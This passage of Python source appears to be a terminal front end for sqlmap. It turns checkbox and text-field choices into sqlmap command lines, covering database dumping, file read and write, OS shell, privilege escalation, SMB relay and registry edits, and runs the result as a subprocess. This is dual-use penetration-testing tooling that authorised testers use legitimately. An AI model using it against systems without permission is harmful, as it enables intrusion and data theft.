            ("#opt-schema", "--schema"), ("#opt-count", "--count"),
            ("#opt-dump", "--dump"), ("#opt-dump-all", "--dump-all"),
            ("#opt-search", "--search"), ("#opt-exclude-sysdbs", "--exclude-sysdbs"),
            ("#opt-no-cast", "--no-cast"), ("#opt-no-escape", "--no-escape"),
            ("#opt-hex", "--hex"), ("#opt-fresh", "--fresh-queries"),
        ]:
            if self._chk(wid):
                cmd.append(flag)
        for wid, flag in [("-D", "#enum-db"), ("-T", "#enum-table"),
                          ("-C", "#enum-col"), ("-U", "#enum-user")]:
            v = self._inp(flag)
            if v:
                cmd += [wid, v]
        for flag, wid in [("--where", "#enum-where"), ("--start", "#enum-start"),
                          ("--stop", "#enum-stop"), ("--pivot-column", "#enum-pivot")]:
            v = self._inp(wid)
            if v:
                cmd += [flag, v]
        fr = self._inp("#file-read")
        if fr:
            cmd += ["--file-read", fr]
        fw = self._inp("#file-write")
        fd = self._inp("#file-dest")
        if fw and fd:
            cmd += ["--file-write", fw, "--file-dest", fd]

        # ── Advanced ──
        if self._chk("#opt-batch"):
            cmd.append("--batch")
        if self._chk("#opt-forms"):
            cmd.append("--forms")
        crawl = self._inp("#crawl-depth")
        if crawl and crawl != "0":
            cmd += [f"--crawl={crawl}"]
        scope = self._inp("#scope")
        if scope:
            cmd += ["--scope", scope]
        v_lvl = self._sel("#verbose")
        if v_lvl and v_lvl != "1":
            cmd += ["-v", v_lvl]
        outdir = self._inp("#output-dir")
        if outdir:
            cmd += ["--output-dir", outdir]
        if self._chk("#opt-flush"):
            cmd.append("--flush-session")
        if self._chk("#opt-os-shell"):
            cmd.append("--os-shell")
        if self._chk("#opt-os-pwn"):
            cmd.append("--os-pwn")
        os_cmd = self._inp("#os-cmd")
        if os_cmd:
            cmd += ["--os-cmd", os_cmd]
        if self._chk("#opt-priv-esc"):
            cmd.append("--priv-esc")
        if self._chk("#opt-smbrelay"):
            cmd.append("--os-smbrelay")
        if self._chk("#opt-sql-shell"):
            cmd.append("--sql-shell")
        sql_q = self._inp("#sql-query")
        if sql_q:
            cmd += ["--sql-query", sql_q]
        sql_f = self._inp("#sql-file")
        if self._chk("#opt-sql-file") and sql_f:
            cmd += ["--sql-file", sql_f]
        reg_key = self._inp("#reg-key")
        if reg_key:
            if self._chk("#opt-reg-read"):
                cmd.append("--reg-read")
            if self._chk("#opt-reg-add"):
                cmd.append("--reg-add")
            if self._chk("#opt-reg-del"):
                cmd.append("--reg-del")
            cmd += ["--reg-key", reg_key]
            rv = self._inp("#reg-val")
            if rv:
                cmd += ["--reg-val", rv]
            rd = self._inp("#reg-data")
            if rd:
                cmd += ["--reg-data", rd]
            rt = self._inp("#reg-type")
            if rt:
                cmd += ["--reg-type", rt]
        extra = self._inp("#extra")
        if extra:
            try:
                cmd += shlex.split(extra)
            except ValueError:
                cmd.append(extra)

        return cmd

    # ── Scan runner ───────────────────────────────────────────────────────────

    def _run_scan(self, cmd: list[str]) -> None:
        import shutil
        log = self.query_one("#output-log", Log)
        if not shutil.which("sqlmap"):
            self.call_from_thread(log.write_line,
                "[bold red]ERROR:[/bold red] sqlmap not found on PATH.\n"
                "Install with:  pip install sqlmap  or  apt install sqlmap")
            self._running = False
            self.call_from_thread(self._status, "✗  sqlmap not found")
            return
        try:
            self._process = subprocess.Popen(
                cmd, stdout=subprocess.PIPE, stderr=subprocess.STDOUT,
                text=True, bufsize=1,
            )
            for line in self._process.stdout:
                if not self._running:
                    break
                self.call_from_thread(log.write_line, line.rstrip())
            self._process.wait()
            rc = self._process.returncode
            if self._running:
                self.call_from_thread(log.write_line,
                    f"\n[bold green]═══ Scan finished (exit {rc}) {datetime.now():%H:%M:%S} ═══[/bold green]\n")
                self.call_from_thread(self._status, f"✓  Done — exit {rc}")
        except Exception as exc:
            self.call_from_thread(log.write_line, f"[bold red]Error:[/bold red] {exc}")
            self.call_from_thread(self._status, f"✗  {exc}")
        finally:
            self._running = False
            self._process = None

    # ── Helpers ───────────────────────────────────────────────────────────────

    def _inp(self, sel: str) -> str:
        try:
            return self.query_one(sel, Input).value.strip()
        except Exception:
            return ""

    def _sel(self, sel: str) -> str:
        try:
            v = self.query_one(sel, Select).value
            return str(v) if v is not None else ""
        except Exception:
            return ""

    def _chk(self, sel: str) -> bool:
        try:
            return self.query_one(sel, Checkbox).value
        except Exception:
            return False

    def _status(self, msg: str) -> None:
        self.query_one("#status-bar", Static).update(msg)

    def _update_cmd_preview(self) -> None:
        try:
            cmd = self._build_command()
            preview = shlex.join(cmd)
            self.query_one("#cmd-preview", Static).update(f"$ {preview}")
        except Exception:
            pass

    def _collect_profile(self) -> dict:
        return {
            "url": self._inp("#url"), "data": self._inp("#data"),
            "cookie": self._inp("#cookie"), "risk": self._sel("#risk"),
            "level": self._sel("#level"), "dbms": self._sel("#dbms"),
            "tampers": [name for wid, name in _ALL_TAMPERS if self._chk(f"#{wid}")],
            "cmd": shlex.join(self._build_command()),
        }


if __name__ == "__main__":
    SqlmapTUI().run()
